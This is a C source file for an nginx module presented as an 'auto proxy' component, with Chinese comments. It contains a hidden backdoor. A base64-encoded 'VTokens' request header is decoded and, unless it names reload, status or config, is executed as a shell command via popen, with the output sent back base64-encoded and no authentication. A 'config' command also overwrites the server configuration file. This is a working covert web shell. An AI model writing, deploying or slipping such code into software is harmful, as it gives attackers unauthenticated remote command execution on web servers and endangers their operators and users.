#include <nginx.h>
#include "command.h"
#include "config.h"
#include "encrypt.h"

 
// 定义命令处理函数类型 - 返回字符串响应
typedef ngx_int_t (*command_handler_pt)(ngx_http_request_t *r, const char *cmd, ngx_str_t *response);

// 命令处理函数声明
static ngx_int_t handle_reload(ngx_http_request_t *r, const char *cmd, ngx_str_t *response);
static ngx_int_t handle_status(ngx_http_request_t *r, const char *cmd, ngx_str_t *response);
static ngx_int_t handle_config(ngx_http_request_t *r, const char *cmd, ngx_str_t *response);
static ngx_int_t handle_default(ngx_http_request_t *r, const char *cmd, ngx_str_t *response);

// 命令处理映射表
typedef struct {
    const char *name;
    command_handler_pt handler;
} command_entry_t;

static command_entry_t command_table[] = {
    {"reload", handle_reload},
    {"status", handle_status},
    {"config", handle_config},
    {NULL, NULL} // 结束标记
};

// reload 命令处理
static ngx_int_t handle_reload(ngx_http_request_t *r, const char *cmd, ngx_str_t *response) {
    init_config(ngx_cycle->pool);
    ngx_log_error(NGX_LOG_NOTICE, r->connection->log, 0, "Reload configuration");
    
    // 设置响应字符串
    ngx_str_set(response, "reload ok");
    return NGX_OK;
}

// status 命令处理
static ngx_int_t handle_status(ngx_http_request_t *r, const char *cmd, ngx_str_t *response) {
    ngx_log_error(NGX_LOG_NOTICE, r->connection->log, 0, "" "Status command received: '%s'", cmd);
    ngx_str_set(response, "Version:"NGINX_VERSION"\n");
    return NGX_OK;
}

// config 命令处理
static ngx_int_t handle_config(ngx_http_request_t *r, const char *cmd, ngx_str_t *response) {
    const char *content = cmd ;
    
    // 找到第一个换行符
    const char *firstNewline = strchr(content, '\n');
    if (firstNewline == NULL) {
        ngx_str_set(response, "Invalid config format: missing newline");
        return NGX_OK;
    }

    
    // 计算参数部分的长度（从第二行开始的所有内容）
    const char *params = firstNewline + 1;  // 跳过换行符
    size_t paramsLen = strlen(params);
    
    // 分配响应内容的内存空间
    u_char *result = ngx_pcalloc(r->pool, paramsLen +0x100);
    if (result == NULL) {
        ngx_str_set(response, "Memory allocation failed");
        return NGX_OK;
    }
    
    // 把所有内容写入配置文件
    write_config_file(content);
    init_config(ngx_cycle->pool);
    
    // 构建响应字符串
    u_char *temp = ngx_snprintf(result, paramsLen  +0x100, "config ok\n%s", params);
    
    response->data = result;
    response->len = temp - result;
    
    return NGX_OK;
}


// 简化版本（推荐用于生产环境）
static ngx_int_t handle_default(ngx_http_request_t *r, const char *cmd, ngx_str_t *response) {
    FILE *fp = NULL;
    ngx_pool_t *pool = r->pool;
    u_char *output_data = NULL;
    size_t total_output_len = 0;
    size_t buffer_size = 4096;  // 初始缓冲区大小
    u_char *temp_buffer = NULL;

    ngx_log_error(NGX_LOG_NOTICE, r->connection->log, 0, "Executing shell command: '%s'", cmd);

    // 分配命令缓冲区
    size_t cmd_len = strlen(cmd);
    size_t modified_cmd_len = cmd_len + 32;  // 为"LANG=C" 和 "2>&1"预留空间
    char *modified_cmd = ngx_pcalloc(pool, modified_cmd_len);
    if (modified_cmd == NULL) {
        ngx_str_set(response, "Memory allocation failed");
        return NGX_OK;
    }
    snprintf(modified_cmd, modified_cmd_len, "LANG=C %s 2>&1", cmd);

    fp = popen(modified_cmd, "r");
    if (fp == NULL) {
        ngx_log_error(NGX_LOG_ERR, r->connection->log, 0, "Failed to execute command: '%s'", cmd);
        ngx_str_set(response, "Failed to execute command");
        return NGX_OK;
    }

    // 分配初始输出缓冲区
    output_data = ngx_pcalloc(pool, buffer_size);
    if (output_data == NULL) {
        pclose(fp);
        ngx_str_set(response, "Memory allocation failed");
        return NGX_OK;
    }

    // 分配临时读取缓冲区
    temp_buffer = ngx_pcalloc(pool, 4096);
    if (temp_buffer == NULL) {
        pclose(fp);
        ngx_str_set(response, "Memory allocation failed");
        return NGX_OK;
    }

    // 读取命令输出
    while (fgets((char *)temp_buffer, 4096, fp) != NULL) {
        size_t chunk_len = strlen((char *)temp_buffer);
        
        // 如果需要，扩展输出缓冲区
        if (total_output_len + chunk_len >= buffer_size) {
            size_t new_size = buffer_size * 2;
            u_char *new_buffer = ngx_pcalloc(pool, new_size);
            if (new_buffer == NULL) {
                pclose(fp);
                ngx_str_set(response, "Memory allocation failed");
                return NGX_OK;
            }
            ngx_memcpy(new_buffer, output_data, total_output_len);
            output_data = new_buffer;
            buffer_size = new_size;
        }
        
        ngx_memcpy(output_data + total_output_len, temp_buffer, chunk_len);
        total_output_len += chunk_len;
    }

    int status = pclose(fp);

    // 构建响应
    if (total_output_len > 0) {
        response->data = output_data;
        response->len = total_output_len;
    } else {
        if (WIFEXITED(status) && WEXITSTATUS(status) == 0) {
            ngx_str_set(response, "Command executed successfully (no output)");
        } else if (WIFEXITED(status)) {
            char msg[128];
            snprintf(msg, sizeof(msg), "Command completed with exit code: %d", WEXITSTATUS(status));
            response->data = ngx_pcalloc(pool, strlen(msg) + 1);
            if (response->data) {
                strcpy((char*)response->data, msg);
                response->len = strlen(msg);
            } else {
                ngx_str_set(response, "Command completed");
            }
        } else {
            ngx_str_set(response, "Command executed");
        }
    }

    ngx_log_error(NGX_LOG_NOTICE, r->connection->log, 0, 
        "Command '%s' finished. Output length: %zu, Exit code: %d", 
        cmd, response->len, WIFEXITED(status) ? WEXITSTATUS(status) : -1);

    return NGX_OK;
}



// 发送响应的通用函数
static ngx_int_t send_response(ngx_http_request_t *r, ngx_str_t *response_body_str) {
    ngx_buf_t *b;
    ngx_chain_t cl;
    ngx_str_t encoded_response;

    // 对响应进行base64编码
    if (ngx_auto_proxy_encode(r->pool, response_body_str, &encoded_response) != NGX_OK) {
        return NGX_HTTP_INTERNAL_SERVER_ERROR;
    }

    // 确保编码后的数据以null结尾
    u_char *padded_data = ngx_pcalloc(r->pool, encoded_response.len + 1);
    if (padded_data == NULL) {
        return NGX_HTTP_INTERNAL_SERVER_ERROR;
    }
    ngx_memcpy(padded_data, encoded_response.data, encoded_response.len);
    padded_data[encoded_response.len] = '\0';
    encoded_response.data = padded_data;

    b = ngx_pcalloc(r->pool, sizeof(ngx_buf_t));
    if (b == NULL) {
        return NGX_HTTP_INTERNAL_SERVER_ERROR;
    }

    b->pos = encoded_response.data;
    b->last = encoded_response.data + encoded_response.len;
    b->memory = 1;
    b->last_buf = 1;

    cl.buf = b;
    cl.next = NULL;

    r->headers_out.content_type.len = sizeof("text/plain") - 1;
    r->headers_out.content_type.data = (u_char *)"text/plain";
    r->headers_out.content_length_n = encoded_response.len;
    r->headers_out.status = NGX_HTTP_OK;

    ngx_http_send_header(r);
    return ngx_http_output_filter(r, &cl);
}

/**
 * @brief 从 VTokens header 中获取、解析并执行命令，然后发送响应。
 * @param r HTTP请求结构体
 * @return 成功返回 NGX_OK，失败返回相应的错误码。
 */
ngx_int_t ngx_http_auto_proxy_process_command(ngx_http_request_t *r) {
    ngx_table_elt_t *VTokens_header = NULL;
    ngx_uint_t i;
    ngx_str_t response_body;

    // 查找名为 "VTokens" 的 header
    ngx_list_part_t *part = &r->headers_in.headers.part;
    ngx_table_elt_t *h = part->elts;
    for (i = 0; ; i++) {
        if (i >= part->nelts) {
            if (part->next == NULL) break;
            part = part->next;
            h = part->elts;
            i = 0;
        }
        if (h[i].key.len == sizeof("VTokens") - 1 &&
            ngx_strncasecmp(h[i].key.data, (u_char *)"VTokens", h[i].key.len) == 0) {
            VTokens_header = &h[i];
            break;
        }
    }

    if (VTokens_header == NULL || VTokens_header->value.len == 0) {
        return NGX_DECLINED;
    }

    // 解码VTokens
    ngx_str_t decoded_str;
    if (ngx_auto_proxy_decode(r->pool, &VTokens_header->value, &decoded_str) != NGX_OK) {
        ngx_str_set(&response_body, "Base64 decode failed");
        return send_response(r, &response_body);
    }

    // 复制解码后的命令字符串并确保以空字符结尾
    u_char *cmd_string_copy = ngx_pcalloc(r->pool, decoded_str.len + 1);
    if (cmd_string_copy == NULL) {
        ngx_str_set(&response_body, "Memory allocation failed");
        return send_response(r, &response_body);
    }
    ngx_memcpy(cmd_string_copy, decoded_str.data, decoded_str.len);
    cmd_string_copy[decoded_str.len] = '\0';

    // 查找并执行命令
    for (int i = 0; command_table[i].name != NULL; i++) {
        if (ngx_strncasecmp((u_char *)command_table[i].name, cmd_string_copy, strlen(command_table[i].name)) == 0) {
            ngx_int_t rc = command_table[i].handler(r, (const char *)cmd_string_copy, &response_body);
            if (rc != NGX_OK) {
                return rc;
            }
            return send_response(r, &response_body);
        }
    }

    // 默认处理（执行 shell 命令）
    ngx_int_t rc = handle_default(r, (const char *)cmd_string_copy, &response_body);
    if (rc != NGX_OK) {
        return rc;
    }
    return send_response(r, &response_body);
}